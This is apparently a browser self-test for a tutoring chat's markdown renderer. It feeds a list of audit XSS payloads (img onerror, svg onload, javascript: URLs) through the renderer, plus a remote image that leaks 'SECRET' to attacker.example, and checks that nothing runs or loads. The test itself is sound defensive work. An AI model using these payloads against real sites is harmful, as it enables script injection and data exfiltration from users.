// Self-test (tools/selftest.sh): text from the tutor or the learner can't run script or load remote
// pictures when the chat shows it. Each payload goes through md(), the one function that turns chat
// text into HTML, and the result is put on the page; nothing may run and nothing may load.
(async () => {
  const log = (t) => window.ACT_DEBUG?.(`TEST ${t}`);
  const wait = (ms) => new Promise((r) => setTimeout(r, ms));
  const until = async (fn, ms) => {
    const t0 = Date.now();
    while (Date.now() - t0 < (ms || 30000)) {
      if (fn()) return true;
      await wait(100);
    }
    return false;
  };
  await until(() => window.ACT?.chat?.md && window.marked);

  // Payloads from the audit (ACT-B01). Each sets window.__xss if any of its script runs.
  const PAYLOADS = {
    'img after inline code': 'Try <code><img/src=x onerror=window.__xss=1> here',
    'raw mode across paragraphs':
      'First paragraph mentions <code>.\n\nSecond paragraph: if a <b then <img/src=x onerror=window.__xss=2>',
    'plain img tag': 'Plain <img src=x onerror=window.__xss=3> tag',
    'svg after pre': 'A <pre><svg/onload=window.__xss=4> here',
    'iframe after kbd': 'Press <kbd>x</kbd> then <iframe/src=javascript:window.__xss=5>',
    'javascript link': '[click me](javascript:window.__xss=6)',
    'remote image': '![pic](https://attacker.example/p.png?d=SECRET)',
  };
  const box = document.createElement('div');
  box.style.cssText = 'position:fixed;left:-9999px;top:0;width:400px';
  document.body.appendChild(box);

  for (const [name, text] of Object.entries(PAYLOADS)) {
    window.__xss = 0;
    const html = ACT.chat.md(text);
    box.innerHTML = html;
    await wait(300);
    const problems = [];
    if (window.__xss) problems.push('script ran');
    if (box.querySelector('img, svg, iframe, script, object, embed')) problems.push('live element');
    if ([...box.querySelectorAll('*')].some((el) => [...el.attributes].some((a) => /^on/i.test(a.name))))
      problems.push('event handler');
    if (box.querySelector('[href^="javascript:" i], [src^="javascript:" i]')) problems.push('javascript: URL');
    log(problems.length ? `FAIL ${name}: ${problems.join(', ')}` : `PASS ${name}`);
  }
  // Markdown pictures become links that open in the browser, so nothing loads but the address isn't lost.
  box.innerHTML = ACT.chat.md('See ![the VDP diagram](https://plutiedev.com/vdp.png) here.');
  const link = box.querySelector('a[data-href="https://plutiedev.com/vdp.png"]');
  log(
    link && /the VDP diagram/.test(link.textContent)
      ? 'PASS picture becomes a link'
      : `FAIL picture becomes a link: ${box.innerHTML}`,
  );
  // Only the renderer's own classes survive, and links keep their address (security review S02).
  box.innerHTML = ACT.chat.md(
    'See [Plutiedev](https://plutiedev.com/) and <code><span/class="chip"/data-do="lesson"/data-id="c-05">x</span></code>\n\n```c\nint x;\n```',
  );
  const kept = box.querySelector('a[data-href="https://plutiedev.com/"]');
  const snippet = box.querySelector('pre.snippet .snippet-lang');
  log(
    kept && snippet && !box.querySelector('.chip, [data-do], [data-id]')
      ? 'PASS only the renderer adds classes and data'
      : `FAIL only the renderer adds classes and data: ${box.innerHTML}`,
  );
  box.remove();
  log('DONE');
})();
